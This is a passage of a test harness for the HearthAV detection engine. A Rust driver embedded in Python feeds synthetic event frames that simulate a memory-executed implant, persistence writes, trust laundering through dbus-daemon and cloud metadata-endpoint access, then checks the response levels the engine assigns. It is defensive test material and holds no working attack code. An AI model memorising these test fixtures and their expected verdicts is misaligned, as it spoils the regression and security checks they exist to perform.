fn parse_edge(s: &str) -> EdgeKind {
    match s {
        "file_write" => EdgeKind::FileWrite,
        "file_read" => EdgeKind::FileRead,
        "clipboard" => EdgeKind::Clipboard,
        "clipboard_exec" => EdgeKind::ClipboardExec,
        "inbound_srv" => EdgeKind::InboundSrv,
        "spawn" => EdgeKind::Spawn,
        _ => EdgeKind::None,
    }
}

fn parse_role(s: &str) -> BenignRole {
    match s {
        "build" => BenignRole::Build,
        "browser" => BenignRole::Browser,
        "backup" => BenignRole::Backup,
        "pkg" => BenignRole::Pkg,
        "gaming" => BenignRole::Gaming,
        "ide" => BenignRole::Ide,
        "server" => BenignRole::Server,
        "pwdmgr" => BenignRole::PwdMgr,
        "container" => BenignRole::Container,
        "esys" => BenignRole::Esys,
        _ => BenignRole::None,
    }
}

fn planes_from_mask(mask: u8) -> Vec<String> {
    let mut out = Vec::new();
    for p in Plane::ALL {
        if (mask & p.bit()) != 0 {
            out.push(p.as_str().to_owned());
        }
    }
    out.sort();
    out
}

fn round4(v: f64) -> f64 {
    if !v.is_finite() {
        return 0.0;
    }
    (v * 10_000.0).round() / 10_000.0
}

#[allow(clippy::too_many_arguments)]
fn encode_v2_frame(
    ts: u64,
    start: u64,
    pstart: u64,
    ino: u64,
    pid: u32,
    ppid: u32,
    dev: u32,
    kind: Kind,
    class: Class,
    uid: u32,
    name: &str,
    zone_id: u32,
    taint_flags: u32,
    ipv4: Option<[u8; 4]>,
    port: u16,
    proto: u8,
    reason: Reason,
) -> [u8; V2_SIZE] {
    let mut f = [0u8; V2_SIZE];
    f[0..8].copy_from_slice(&ts.to_le_bytes());
    f[8..16].copy_from_slice(&start.to_le_bytes());
    f[16..24].copy_from_slice(&pstart.to_le_bytes());
    // bytes 24..32 = cgroup, bytes 32..40 = ino, bytes 40..48 = count
    f[32..40].copy_from_slice(&ino.to_le_bytes());
    f[48..52].copy_from_slice(&pid.to_le_bytes());
    f[52..56].copy_from_slice(&ppid.to_le_bytes());
    f[56..60].copy_from_slice(&dev.to_le_bytes());
    f[60..64].copy_from_slice(&(kind as u32).to_le_bytes());
    f[64..68].copy_from_slice(&(class as u32).to_le_bytes());
    f[68..72].copy_from_slice(&uid.to_le_bytes());
    let nb = name.as_bytes();
    let nlen = nb.len().min(16);
    f[72..72 + nlen].copy_from_slice(&nb[..nlen]);
    f[92..96].copy_from_slice(&zone_id.to_le_bytes());
    f[96..100].copy_from_slice(&taint_flags.to_le_bytes());
    if let Some(oct) = ipv4 {
        f[104..108].copy_from_slice(&oct);
        f[122] = 2; // AF_INET
    }
    f[120..122].copy_from_slice(&port.to_le_bytes());
    f[123] = proto;
    f[124] = reason as u8;
    f
}

/// Exact replica of live committed H13 (7ff2b2f) `service.rs:1571-1618` using
/// `MeshEngine::is_scoring_primary_card(c.rule)` directly from the live crate.
fn service_rs_h13_step(
    pipeline: &mut Pipeline,
    mesh: &mut MeshEngine,
    frame: &[u8; V2_SIZE],
    ctx: Context,
    pkg_map: &BTreeMap<(u32, u64), String>,
) -> (Vec<String>, Vec<(String, u8, String, f64, Vec<String>, bool)>) {
    let cards = pipeline.feed_with_context(frame, ctx).expect("valid v2 frame");
    let verified_pkg_path = Event::decode(frame).ok().and_then(|ev| {
        if ev.reason != Reason::None {
            return None;
        }
        if ev.kind == Kind::Exec || ev.kind == Kind::Execveat {
            let path = if ev.ino > 0 {
                pkg_map.get(&(ev.dev, ev.ino)).cloned()
            } else {
                None
            };
            mesh.register_exec_role(ev.pid, ev.start, path.as_deref().unwrap_or(""));
            path
        } else if ev.kind == Kind::Exit {
            mesh.unregister_exec_role(ev.pid, ev.start);
            None
        } else {
            None
        }
    });
    let card_rules: Vec<String> = cards.iter().map(|c| c.rule.to_owned()).collect();
    let has_primary_card = cards
        .iter()
        .any(|c| MeshEngine::is_scoring_primary_card(c.rule));
    let mut verdicts = Vec::new();
    for c in cards {
        if !(has_primary_card && c.rule == "fusion.major") {
            let mv = mesh.ingest_fusion_card_with_path(&c, verified_pkg_path.as_deref());
            verdicts.push((
                c.rule.to_owned(),
                mv.response_level,
                mv.rule_id.to_owned(),
                round4(mv.log_e_total),
                planes_from_mask(mv.active_planes_mask),
                mv.skipped_fastpath,
            ));
        }
    }
    (card_rules, verdicts)
}

fn main() {
    let mut buf = String::new();
    io::stdin().read_to_string(&mut buf).expect("stdin");
    let probes: Vec<ProbeIn> = serde_json::from_str(&buf).expect("parse probes");
    let mut results = Vec::with_capacity(probes.len());

    for pr in probes {
        let mut eng = MeshEngine::new(parse_mode(&pr.mode), parse_power(&pr.power));
        let mut max_level = 0u8;
        let mut final_level = 0u8;
        let mut final_rule = "mesh.none".to_owned();
        let mut final_log_e = 0.0f64;
        let mut final_planes: Vec<String> = Vec::new();
        let mut final_tactics = 0u8;
        let mut cue_counts: BTreeMap<String, u64> = BTreeMap::new();
        let mut tagged: BTreeMap<String, TaggedOut> = BTreeMap::new();

        for st in &pr.steps {
            match st.action.as_str() {
                "register_exec_role" => {
                    eng.register_exec_role(st.pid, st.start_ns, &st.verified_path);
                    continue;
                }
                "unregister_exec_role" => {
                    eng.unregister_exec_role(st.pid, st.start_ns);
                    continue;
                }
                "set_mode" => {
                    eng.set_mode(parse_mode(&st.mode));
                    if !st.tag.is_empty() {
                        let s = eng.stats();
                        tagged.insert(
                            st.tag.clone(),
                            TaggedOut {
                                response_level: 0,
                                log_e_total: 0.0,
                                active_planes: Vec::new(),
                                tactic_count: 0,
                                rule_id: format!("op.set_mode.{}", st.mode),
                                cues: Vec::new(),
                                learning_frozen: s.learning_frozen,
                                skipped_fastpath: false,
                                wakes_so_far: Some(s.coalesced_wake_bursts),
                            },
                        );
                    }
                    continue;
                }
                "set_power" => {
                    eng.set_power(parse_power(&st.power));
                    if !st.tag.is_empty() {
                        let s = eng.stats();
                        tagged.insert(
                            st.tag.clone(),
                            TaggedOut {
                                response_level: 0,
                                log_e_total: 0.0,
                                active_planes: Vec::new(),
                                tactic_count: 0,
                                rule_id: format!("op.set_power.{}", st.power),
                                cues: Vec::new(),
                                learning_frozen: s.learning_frozen,
                                skipped_fastpath: false,
                                wakes_so_far: Some(s.coalesced_wake_bursts),
                            },
                        );
                    }
                    continue;
                }
                "resume_learning" => {
                    eng.resume_learning();
                    continue;
                }
                "force_resume_after_integrity_reset" => {
                    eng.force_resume_after_integrity_reset();
                    continue;
                }
                "ingest" => {}
                _ => continue,
            }

            let ev_val = match st.e_value_special.as_str() {
                "nan" => f64::NAN,
                "inf" => f64::INFINITY,
                "-inf" => f64::NEG_INFINITY,
                _ => st.e_value,
            };
            let obs = MeshObservation {
                ts_ns: st.ts_ns,
                plane: parse_plane(&st.plane),
                tactic: parse_tactic(&st.tactic),
                e_value: ev_val,
                pid: st.pid,
                start_ns: st.start_ns,
                lineage_id: st.lineage_id,
                artifact_ino: st.artifact_ino,
                peer_hash: st.peer_hash,
                cause_key: st.cause_key,
                edge_kind: parse_edge(&st.edge_kind),
                target_lineage: st.target_lineage,
                benign_role: parse_role(&st.benign_role),
                hard_invariant: st.hard_invariant,
                verified_trap: st.verified_trap,
                cue_nonce: st.cue_nonce,
                independent_physical: st.independent_physical,
                telemetry_loss: st.telemetry_loss,
            };
            let v = eng.ingest(&obs);
            final_level = v.response_level;
            if v.response_level > max_level {
                max_level = v.response_level;
            }
            final_rule = v.rule_id.to_owned();
            final_log_e = round4(v.log_e_total);
            final_planes = planes_from_mask(v.active_planes_mask);
            final_tactics = v.tactic_count;
            let mut step_cues = Vec::new();
            for c in &v.cues {
                let cname = c.kind.as_str().to_owned();
                *cue_counts.entry(cname.clone()).or_insert(0) += 1;
                step_cues.push(cname);
            }
            if !st.tag.is_empty() {
                tagged.insert(
                    st.tag.clone(),
                    TaggedOut {
                        response_level: v.response_level,
                        log_e_total: final_log_e,
                        active_planes: final_planes.clone(),
                        tactic_count: v.tactic_count,
                        rule_id: final_rule.clone(),
                        cues: step_cues,
                        learning_frozen: v.learning_frozen,
                        skipped_fastpath: v.skipped_fastpath,
                        wakes_so_far: None,
                    },
                );
            }
        }

        let mut extra: BTreeMap<String, serde_json::Value> = BTreeMap::new();

        // L5E_01 Live Rust Pipeline + H13 service.rs RC-34 check
        if pr.extra_spec.get("check_h13_rc34_live_pipeline").and_then(|v| v.as_bool()).unwrap_or(false) {
            let mut pipe = Pipeline::default();
            let mut mesh_hd = MeshEngine::new(MeshMode::Adaptive, MeshPower::Battery);
            let mut pkg_map = BTreeMap::new();
            pkg_map.insert((1u32, 71801u64), "/usr/bin/dbus-daemon".to_owned());
            pkg_map.insert((1u32, 71802u64), "/usr/bin/gnome-shell".to_owned());
            let ts0 = 180_000 * SECOND;

            // Ordering 1 (last_pid == P1): /tmp/implant (7150) -> fork child (7151) -> child emits minor card ->
            // P1 emits persistence -> child execs /usr/bin/dbus-daemon & exits -> P1 hits fw.feed -> MUST stay R4!
            let f1 = encode_v2_frame(ts0, 71501, 1, 71901, 7150, 1, 0, Kind::Exec, Class::MemfdExec, 1000, "implant", 0, MEMFD, None, 0, 0, Reason::None);
            service_rs_h13_step(&mut pipe, &mut mesh_hd, &f1, Context { ephemeral_exec: true, ..Default::default() }, &pkg_map);
            let f2 = encode_v2_frame(ts0 + 50_000_000, 71502, 71501, 0, 7151, 7150, 0, Kind::Fork, Class::Other, 1000, "implant", 0, 0, None, 0, 0, Reason::None);
            service_rs_h13_step(&mut pipe, &mut mesh_hd, &f2, Context::default(), &pkg_map);
            let f3 = encode_v2_frame(ts0 + 100_000_000, 71502, 71501, 0, 7151, 7150, 0, Kind::Connect, Class::Tcp, 1000, "implant", 0, 0, Some([198, 51, 100, 71]), 443, 6, Reason::Uncategorized);
            service_rs_h13_step(&mut pipe, &mut mesh_hd, &f3, Context::default(), &pkg_map);
            let f4 = encode_v2_frame(ts0 + 150_000_000, 71501, 1, 71902, 7150, 1, 1, Kind::Write, Class::SensitivePersistence, 1000, "implant", 0, MEMFD, None, 0, 0, Reason::None);
            service_rs_h13_step(&mut pipe, &mut mesh_hd, &f4, Context::default(), &pkg_map);
            let f5 = encode_v2_frame(ts0 + 200_000_000, 71502, 71501, 71801, 7151, 7150, 1, Kind::Exec, Class::Other, 1000, "dbus-daemon", 0, 0, None, 0, 0, Reason::None);
            service_rs_h13_step(&mut pipe, &mut mesh_hd, &f5, Context::default(), &pkg_map);
            let f6 = encode_v2_frame(ts0 + 250_000_000, 71502, 71501, 0, 7151, 7150, 0, Kind::Exit, Class::Other, 1000, "dbus-daemon", 0, 0, None, 0, 0, Reason::None);
            service_rs_h13_step(&mut pipe, &mut mesh_hd, &f6, Context::default(), &pkg_map);
            let f7 = encode_v2_frame(ts0 + 300_000_000, 71501, 1, 0, 7150, 1, 0, Kind::Connect, Class::Tcp, 1000, "implant", 0, MEMFD, Some([198, 51, 100, 72]), 443, 6, Reason::Feed);
            let (_, v7) = service_rs_h13_step(&mut pipe, &mut mesh_hd, &f7, Context::default(), &pkg_map);

            // Ordering 2 (last_pid == P2 -> dbus-daemon exec -> exit -> P1 attacks):
            let g1 = encode_v2_frame(ts0 + SECOND, 71601, 1, 71911, 7160, 1, 0, Kind::Exec, Class::MemfdExec, 1000, "implant2", 0, MEMFD, None, 0, 0, Reason::None);
            service_rs_h13_step(&mut pipe, &mut mesh_hd, &g1, Context { ephemeral_exec: true, ..Default::default() }, &pkg_map);
            let g2 = encode_v2_frame(ts0 + SECOND + 50_000_000, 71602, 71601, 0, 7161, 7160, 0, Kind::Fork, Class::Other, 1000, "implant2", 0, 0, None, 0, 0, Reason::None);
            service_rs_h13_step(&mut pipe, &mut mesh_hd, &g2, Context::default(), &pkg_map);
            let g3 = encode_v2_frame(ts0 + SECOND + 100_000_000, 71602, 71601, 0, 7161, 7160, 0, Kind::Connect, Class::Tcp, 1000, "implant2", 0, 0, Some([198, 51, 100, 73]), 443, 6, Reason::Uncategorized);
            service_rs_h13_step(&mut pipe, &mut mesh_hd, &g3, Context::default(), &pkg_map);
            let g4 = encode_v2_frame(ts0 + SECOND + 150_000_000, 71602, 71601, 71801, 7161, 7160, 1, Kind::Exec, Class::Other, 1000, "dbus-daemon", 0, 0, None, 0, 0, Reason::None);
            service_rs_h13_step(&mut pipe, &mut mesh_hd, &g4, Context::default(), &pkg_map);
            let g5 = encode_v2_frame(ts0 + SECOND + 200_000_000, 71602, 71601, 0, 7161, 7160, 0, Kind::Exit, Class::Other, 1000, "dbus-daemon", 0, 0, None, 0, 0, Reason::None);
            service_rs_h13_step(&mut pipe, &mut mesh_hd, &g5, Context::default(), &pkg_map);
            let g6 = encode_v2_frame(ts0 + SECOND + 250_000_000, 71601, 1, 0, 7160, 1, 0, Kind::Connect, Class::Tcp, 1000, "implant2", 0, MEMFD, Some([198, 51, 100, 74]), 443, 6, Reason::Feed);
            let (_, vg6) = service_rs_h13_step(&mut pipe, &mut mesh_hd, &g6, Context::default(), &pkg_map);

            // Control: legitimate /usr/bin/gnome-shell stays R2!
            let h1 = encode_v2_frame(ts0 + 2 * SECOND, 71701, 1, 71802, 7170, 1, 1, Kind::Exec, Class::Other, 1000, "gnome-shell", 0, 0, None, 0, 0, Reason::None);
            service_rs_h13_step(&mut pipe, &mut mesh_hd, &h1, Context::default(), &pkg_map);
            let h2 = encode_v2_frame(ts0 + 2 * SECOND + 50_000_000, 71701, 1, 0, 7170, 1, 0, Kind::Rwx, Class::Other, 1000, "gnome-shell", 0, MEMFD, None, 0, 0, Reason::None);
            service_rs_h13_step(&mut pipe, &mut mesh_hd, &h2, Context::default(), &pkg_map);
            let h3 = encode_v2_frame(ts0 + 2 * SECOND + 100_000_000, 71701, 1, 0, 7170, 1, 0, Kind::Connect, Class::Tcp, 1000, "gnome-shell", 0, 0, Some([198, 51, 100, 75]), 443, 6, Reason::Feed);
            let (_, vh3) = service_rs_h13_step(&mut pipe, &mut mesh_hd, &h3, Context::default(), &pkg_map);

            extra.insert("rc34_live_ord1_level".to_owned(), serde_json::json!(v7.last().map(|x| x.1).unwrap_or(0)));
            extra.insert("rc34_live_ord1_rule".to_owned(), serde_json::json!(v7.last().map(|x| x.2.clone()).unwrap_or_default()));
            extra.insert("rc34_live_ord2_level".to_owned(), serde_json::json!(vg6.last().map(|x| x.1).unwrap_or(0)));
            extra.insert("rc34_live_ord2_rule".to_owned(), serde_json::json!(vg6.last().map(|x| x.2.clone()).unwrap_or_default()));
            extra.insert("rc34_live_gnome_ctrl_level".to_owned(), serde_json::json!(vh3.last().map(|x| x.1).unwrap_or(0)));
            extra.insert("rc34_live_gnome_ctrl_rule".to_owned(), serde_json::json!(vh3.last().map(|x| x.2.clone()).unwrap_or_default()));
        }

        // L5E_03 Live warmed Rust Pipeline + MeshEngine::is_scoring_primary_card + H13 service.rs check
        if pr.extra_spec.get("check_h13_rc36_live_pipeline_and_service").and_then(|v| v.as_bool()).unwrap_or(false) {
            // Subtest A: Warmed 5-day learner -> Tier-Zero Cloud IMDS 169.254.169.254:80 -> ["fusion.suspicion", "fusion.major"] -> R3!
            let mut pipe_d = Pipeline::default();
            let mut mesh_d = MeshEngine::new(MeshMode::Adaptive, MeshPower::Battery);
            let mut warm_ts = 10 * SECOND;
            for day in 0..5u64 {
                let base = 10 * SECOND + day * 86_400 * SECOND;
                for i in 0..200u32 {
                    let pid = 7300 + (day as u32) * 300 + i;
                    let st = 2000 + (day * 300) + u64::from(i);
                    let f_fork = encode_v2_frame(base + u64::from(i) * 10 * SECOND, st, 1, 0, pid, 1, 0, Kind::Fork, Class::Other, 1000, "ls", 0, 0, None, 0, 0, Reason::None);
                    let _ = pipe_d.feed_with_context(&f_fork, Context::default());
                    let f_open = encode_v2_frame(base + u64::from(i) * 10 * SECOND + 10_000_000, st, 1, 100, pid, 1, 1, Kind::Open, Class::Other, 1000, "ls", 0, 0, None, 0, 0, Reason::None);
                    let _ = pipe_d.feed_with_context(&f_open, Context::default());
                    warm_ts = base + u64::from(i) * 10 * SECOND + 20_000_000;
                }
            }
            let tz = warm_ts + 86_400 * SECOND;
            let f_commit = encode_v2_frame(tz, 99888, 1, 0, 9988, 1, 0, Kind::Fork, Class::Other, 1000, "ls", 0, 0, None, 0, 0, Reason::None);
            let _ = pipe_d.feed_with_context(&f_commit, Context::default());
            let fd1 = encode_v2_frame(tz + 5 * SECOND, 73501, 1, 0, 7350, 1, 0, Kind::Connect, Class::Tcp, 1000, "agent", 1, 0, Some([198, 51, 100, 93]), 443, 6, Reason::Zone);
            let (cd1, _) = service_rs_h13_step(&mut pipe_d, &mut mesh_d, &fd1, Context::default(), &BTreeMap::new());
            let fd2 = encode_v2_frame(tz + 7 * SECOND, 73501, 1, 0, 7350, 1, 0, Kind::Connect, Class::Tcp, 1000, "agent", 1, 0, Some([169, 254, 169, 254]), 80, 6, Reason::Zone);
            let (cd2, vd2) = service_rs_h13_step(&mut pipe_d, &mut mesh_d, &fd2, Context::default(), &BTreeMap::new());

            // Subtest B: MemfdExec ["sensor.memory_execution", "fusion.major"] + SensitivePersistence -> skips redundant fusion.major, preserves Memory, reaches R3!
            let mut pipe_m = Pipeline::default();
            let mut mesh_m = MeshEngine::new(MeshMode::Adaptive, MeshPower::Battery);
            let tm = 183_000 * SECOND;
            let fm1 = encode_v2_frame(tm, 73601, 1, 73901, 7360, 1, 0, Kind::Exec, Class::MemfdExec, 1000, "implant", 0, MEMFD, None, 0, 0, Reason::None);
            let (cm1, vm1) = service_rs_h13_step(&mut pipe_m, &mut mesh_m, &fm1, Context { ephemeral_exec: true, ..Default::default() }, &BTreeMap::new());
            let fm2 = encode_v2_frame(tm + SECOND, 73601, 1, 73902, 7360, 1, 1, Kind::Write, Class::SensitivePersistence, 1000, "implant", 0, MEMFD, None, 0, 0, Reason::None);
            let (cm2, vm2) = service_rs_h13_step(&mut pipe_m, &mut mesh_m, &fm2, Context::default(), &BTreeMap::new());

            // Subtest C: ["fw.shadow", "fusion.major"] does NOT drop fusion.major!
            let mut mesh_s = MeshEngine::new(MeshMode::Adaptive, MeshPower::Battery);
            let c_pre = Card { rule: "fw.uncategorized", uid: 1000, pid: 7370, start: 73701, ts: tm, lineage: 737001, score: 3.2, ..Card::default() };
            mesh_s.ingest_fusion_card(&c_pre);
            let pair = vec![
                Card { rule: "fw.shadow", uid: 1000, pid: 7370, start: 73701, ts: tm + SECOND, lineage: 737001, score: 0.0, ..Card::default() },
                Card { rule: "fusion.major", uid: 1000, pid: 7370, start: 73701, ts: tm + SECOND, lineage: 737001, score: 7.4, major: true, ..Card::default() },
            ];
            let shadow_has_primary = pair.iter().any(|c| MeshEngine::is_scoring_primary_card(c.rule));
            let mut shadow_final_lvl = 0u8;
            let mut shadow_final_planes = Vec::new();
            let mut shadow_ingested_major = false;
            for c in pair {
                if !(shadow_has_primary && c.rule == "fusion.major") {
                    if c.rule == "fusion.major" {
                        shadow_ingested_major = true;
                    }
                    let mv = mesh_s.ingest_fusion_card(&c);
                    shadow_final_lvl = mv.response_level;
                    shadow_final_planes = planes_from_mask(mv.active_planes_mask);
                }
            }

            extra.insert("rc36_warmed_zone1_cards".to_owned(), serde_json::json!(cd1));
            extra.insert("rc36_warmed_imds_cards".to_owned(), serde_json::json!(cd2));
            extra.insert("rc36_warmed_imds_verdicts_count".to_owned(), serde_json::json!(vd2.len()));
            extra.insert("rc36_warmed_imds_level".to_owned(), serde_json::json!(vd2.last().map(|x| x.1).unwrap_or(0)));
            extra.insert("rc36_warmed_imds_rule".to_owned(), serde_json::json!(vd2.last().map(|x| x.2.clone()).unwrap_or_default()));
            extra.insert("rc36_warmed_imds_log_e".to_owned(), serde_json::json!(vd2.last().map(|x| x.3).unwrap_or(0.0)));
            extra.insert("rc36_warmed_imds_planes".to_owned(), serde_json::json!(vd2.last().map(|x| x.4.clone()).unwrap_or_default()));
            extra.insert("rc36_memfd_frame1_cards".to_owned(), serde_json::json!(cm1));
            extra.insert("rc36_memfd_frame1_ingested_count".to_owned(), serde_json::json!(vm1.len()));
            extra.insert("rc36_memfd_frame1_planes".to_owned(), serde_json::json!(vm1.last().map(|x| x.4.clone()).unwrap_or_default()));
            extra.insert("rc36_memfd_persist_cards".to_owned(), serde_json::json!(cm2));
            extra.insert("rc36_memfd_persist_level".to_owned(), serde_json::json!(vm2.last().map(|x| x.1).unwrap_or(0)));
            extra.insert("rc36_memfd_persist_planes".to_owned(), serde_json::json!(vm2.last().map(|x| x.4.clone()).unwrap_or_default()));
            extra.insert("rc36_shadow_has_primary".to_owned(), serde_json::json!(shadow_has_primary));
            extra.insert("rc36_shadow_ingested_major".to_owned(), serde_json::json!(shadow_ingested_major));
            extra.insert("rc36_shadow_final_level".to_owned(), serde_json::json!(shadow_final_lvl));
            extra.insert("rc36_shadow_final_planes".to_owned(), serde_json::json!(shadow_final_planes));
            extra.insert("is_scoring_suspicion".to_owned(), serde_json::json!(MeshEngine::is_scoring_primary_card("fusion.suspicion")));
            extra.insert("is_scoring_fw_shadow".to_owned(), serde_json::json!(MeshEngine::is_scoring_primary_card("fw.shadow")));
            extra.insert("is_scoring_fusion_major".to_owned(), serde_json::json!(MeshEngine::is_scoring_primary_card("fusion.major")));
            extra.insert("is_scoring_mem_exec".to_owned(), serde_json::json!(MeshEngine::is_scoring_primary_card("sensor.memory_execution")));
            extra.insert("is_scoring_fw_feed".to_owned(), serde_json::json!(MeshEngine::is_scoring_primary_card("fw.feed")));
        }

        let stats = eng.stats();
        results.push(ProbeOut {
            probe_id: pr.probe_id,
            max_level,
            final_level,
            final_rule_id: final_rule,
            final_log_e,
            final_active_planes: final_planes,
            final_tactic_count: final_tactics,
            cues_emitted: stats.cues_emitted,
            coalesced_wake_bursts: stats.coalesced_wake_bursts,
            cues_clamped: stats.cues_clamped,
            learning_frozen: stats.learning_frozen,
            cold_entities: stats.cold_entities,
            latch_entities: stats.latch_entities,
            fixed_memory_bytes: stats.fixed_memory_bytes,
            emitted_cue_counts: cue_counts,
            tagged,
            extra,
        });
    }

    println!("{}", serde_json::to_string(&results).expect("serialize"));
}
""").lstrip()


def run_rust_driver(probes: list[dict[str, Any]]) -> dict[str, dict[str, Any]]:
    """Compile and execute the Law 5e Rust driver offline against read-only /repo inside Docker."""
    payload = json.dumps(
        [
            {
                "probe_id": p["probe_id"],
                "mode": p["mode"],
                "power": p["power"],
                "steps": p["steps"],
                "extra_spec": p.get("extra_spec", {}),
            }
            for p in probes
        ]
    ).encode("utf-8")

    with tempfile.TemporaryDirectory(prefix="rt_law5e_rust_") as td:
        src_path = Path(td) / "driver_main.rs"
        src_path.write_text(RUST_DRIVER_MAIN_RS, encoding="utf-8")
        cmd = [
            "docker",
            "run",
            "--rm",
            "-i",
            "--network",
            "none",
            "-v",
            f"{REPO_ROOT}:/repo:ro",
            "-v",
            "/home/self/.cargo:/opt/cargo_cache:ro",
            "-v",
            f"{src_path}:/opt/driver_main.rs:ro",
            "-e",
            "CARGO_HOME=/opt/cargo_cache",
            "-e",
            "CARGO_TARGET_DIR=/tmp/target",
            "hearthav-lab:phase3",
            "bash",
            "-lc",
            (
                "set -euo pipefail; "
                "mkdir -p /tmp/rt5e_drv/src; "
                "cp /repo/HearthAV/core/Cargo.lock /tmp/rt5e_drv/Cargo.lock; "
                "cp /opt/driver_main.rs /tmp/rt5e_drv/src/main.rs; "
                "cat > /tmp/rt5e_drv/Cargo.toml <<'EOF'\n"
                "[package]\n"
                "name = \"rt-law5e-driver\"\n"
                "version = \"0.1.0\"\n"
                "edition = \"2021\"\n\n"
                "[dependencies]\n"
                "hearth-abi = { path = \"/repo/HearthAV/core/crates/hearth-abi\" }\n"
                "hearth-fusion = { path = \"/repo/HearthAV/core/crates/hearth-fusion\" }\n"
                "serde = { version = \"1\", features = [\"derive\"] }\n"
                "serde_json = \"1\"\n"
                "EOF\n"
                "cargo build --manifest-path /tmp/rt5e_drv/Cargo.toml --offline --quiet; "
                "/tmp/target/debug/rt-law5e-driver"
            ),
        ]
        proc = subprocess.run(cmd, input=payload, capture_output=True, check=False)
        if proc.returncode != 0:
            raise RuntimeError(
                f"Rust driver failed (rc={proc.returncode}):\n"
                f"STDERR:\n{proc.stderr.decode('utf-8', errors='replace')}\n"
                f"STDOUT:\n{proc.stdout.decode('utf-8', errors='replace')}"
            )
        rows = json.loads(proc.stdout.decode("utf-8"))
        return {row["probe_id"]: row for row in rows}


def check_parity(py_out: dict[str, Any], rs_out: dict[str, Any]) -> tuple[bool, list[str]]:
    diffs: list[str] = []
    for k in (
        "max_level",
        "final_level",
        "final_rule_id",
        "final_active_planes",
        "final_tactic_count",
        "cues_emitted",
        "coalesced_wake_bursts",
        "cues_clamped",
        "learning_frozen",
        "cold_entities",
        "latch_entities",
        "emitted_cue_counts",
    ):
        if py_out[k] != rs_out[k]:
            diffs.append(f"{k}: py={py_out[k]!r} != rs={rs_out[k]!r}")
    if abs(float(py_out["final_log_e"]) - float(rs_out["final_log_e"])) > 0.0005:
        diffs.append(f"final_log_e: py={py_out['final_log_e']} != rs={rs_out['final_log_e']}")

    all_tags = sorted(set(py_out["tagged"].keys()) | set(rs_out["tagged"].keys()))
    for tg in all_tags:
        pt = py_out["tagged"].get(tg)
        rt = rs_out["tagged"].get(tg)
        if pt is None or rt is None:
            diffs.append(f"tag[{tg}]: missing on one side")
            continue
        for tk in (
            "response_level",
            "active_planes",
            "tactic_count",
            "rule_id",
            "cues",
            "learning_frozen",
            "skipped_fastpath",
        ):
            if pt[tk] != rt[tk]:
                diffs.append(f"tag[{tg}].{tk}: py={pt[tk]!r} != rs={rt[tk]!r}")
        if abs(float(pt["log_e_total"]) - float(rt["log_e_total"])) > 0.0005:
            diffs.append(f"tag[{tg}].log_e_total: py={pt['log_e_total']} != rs={rt['log_e_total']}")
        if "wakes_so_far" in pt and pt["wakes_so_far"] != rt.get("wakes_so_far"):
            diffs.append(f"tag[{tg}].wakes_so_far: py={pt['wakes_so_far']} != rs={rt.get('wakes_so_far')}")
    return len(diffs) == 0, diffs


def evaluate_security(
    probe: dict[str, Any],
    py_out: dict[str, Any],
    rs_out: dict[str, Any],
    parity_ok: bool,
    parity_diffs: list[str],
) -> tuple[bool, list[str]]:
    fails: list[str] = []
    pid = probe["probe_id"]
    if not parity_ok:
        fails.append(f"Rust<->Python parity divergence: {'; '.join(parity_diffs[:6])}")

    if pid == "L5E_01_RC34_SHARED_LINEAGE_ALL_ORDERINGS_ESYS_AND_PKG_LAUNDERING_DEFEATED":
        for lang, out in (("python", py_out), ("rust", rs_out)):
            t = out["tagged"]
            for key in ("permA_p1_network_r4", "permA_p1_canary_r4", "permB_pid0_post_exit_r4", "permB_p1_post_exit_r4"):
                if t[key]["response_level"] < 4 or t[key]["rule_id"] == "mesh.esys_advisory_only":
                    fails.append(f"RC-34 ({lang}): {key} leaked E_sys immunity: {t[key]}")
            if t["permB2_parent_implant_r3_plus"]["response_level"] < 3 or t["permB2_parent_implant_r3_plus"]["rule_id"] == "mesh.esys_advisory_only":
                fails.append(f"RC-34 ({lang}): live dbus child tainted parent implant: {t['permB2_parent_implant_r3_plus']}")
            for key in ("permB2_live_dbus_child_r2", "permB2_live_dbus_still_r2", "ctrlD_legit_gnome_shell_r2"):
                if t[key]["response_level"] > 2 or (t[key]["response_level"] == 2 and t[key]["rule_id"] != "mesh.esys_advisory_only"):
                    fails.append(f"RC-34 ({lang}): legitimate E_sys {key} lost protection: {t[key]}")
            if t["ctrlD_legit_gnome_shell_r2"]["response_level"] != 2 or t["ctrlD_legit_gnome_shell_r2"]["rule_id"] != "mesh.esys_advisory_only":
                fails.append(f"RC-34 ({lang}): gnome-shell control not capped at R2 advisory: {t['ctrlD_legit_gnome_shell_r2']}")
            for key in ("permC1_pkg_launder_p1_defeated_r3", "permC2_pkg_launder_p2_exit_defeated_r3"):
                if t[key]["response_level"] < 3 or float(t[key]["log_e_total"]) < 3.8:
                    fails.append(f"RC-34 ({lang}): {key} laundered Pkg 0.35x discount: {t[key]}")
        ex_py = py_out["extra"]
        if not (ex_py.get("rust_rc34_last_pid_start_guard") and ex_py.get("py_rc34_last_pid_start_guard")):
            fails.append(f"RC-34 live source guard missing: {ex_py}")
        ex_rs = rs_out["extra"]
        if int(ex_rs.get("rc34_live_ord1_level", 0)) < 4 or ex_rs.get("rc34_live_ord1_rule") == "mesh.esys_advisory_only":
            fails.append(f"RC-34 (rust live Pipeline ord1): implant laundered E_sys: {ex_rs}")
        if int(ex_rs.get("rc34_live_ord2_level", 0)) < 3 or ex_rs.get("rc34_live_ord2_rule") == "mesh.esys_advisory_only":
            fails.append(f"RC-34 (rust live Pipeline ord2): implant laundered E_sys: {ex_rs}")
        if int(ex_rs.get("rc34_live_gnome_ctrl_level", 0)) != 2 or ex_rs.get("rc34_live_gnome_ctrl_rule") != "mesh.esys_advisory_only":
            fails.append(f"RC-34 (rust live Pipeline gnome control): failed R2 advisory cap: {ex_rs}")

    elif pid == "L5E_02_RC35_BARE_PID_TTL_NON_SYNTHETIC_ESYS_AND_DIFFERENT_PID_ISOLATION":
        for lang, out in (("python", py_out), ("rust", rs_out)):
            t = out["tagged"]
            if t["c1_legit_2s_merge_r3"]["response_level"] < 3 or "memory" not in t["c1_legit_2s_merge_r3"]["active_planes"]:
                fails.append(f"RC-35 ({lang}): legitimate <=2s bare-PID merge failed R3: {t['c1_legit_2s_merge_r3']}")
            if t["c1_legit_1s_bare_correlates_r4"]["response_level"] < 4 or "memory" not in t["c1_legit_1s_bare_correlates_r4"]["active_planes"]:
                fails.append(f"RC-35 ({lang}): legitimate +1s bare-PID correlation failed R4: {t['c1_legit_1s_bare_correlates_r4']}")
            for key in ("c2_recycled_4s_isolated", "c2_recycled_1h_isolated", "c4_diff_pid_keepalive_isolated"):
                if t[key]["response_level"] >= 3 or "memory" in t[key]["active_planes"]:
